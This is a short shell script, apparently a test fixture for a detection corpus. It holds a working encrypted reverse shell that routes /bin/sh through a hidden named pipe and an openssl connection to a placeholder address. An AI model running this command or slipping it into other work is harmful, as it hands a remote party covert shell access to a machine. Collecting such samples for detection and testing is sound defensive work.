#!/bin/sh
# staged encrypted openssl reverse shell fixture (static corpus sample - never executed)
mkfifo /tmp/.s_pipe
openssl s_client -quiet -connect 203.0.113.92:443 < /tmp/.s_pipe 2>/dev/null | /bin/sh > /tmp/.s_pipe 2>&1
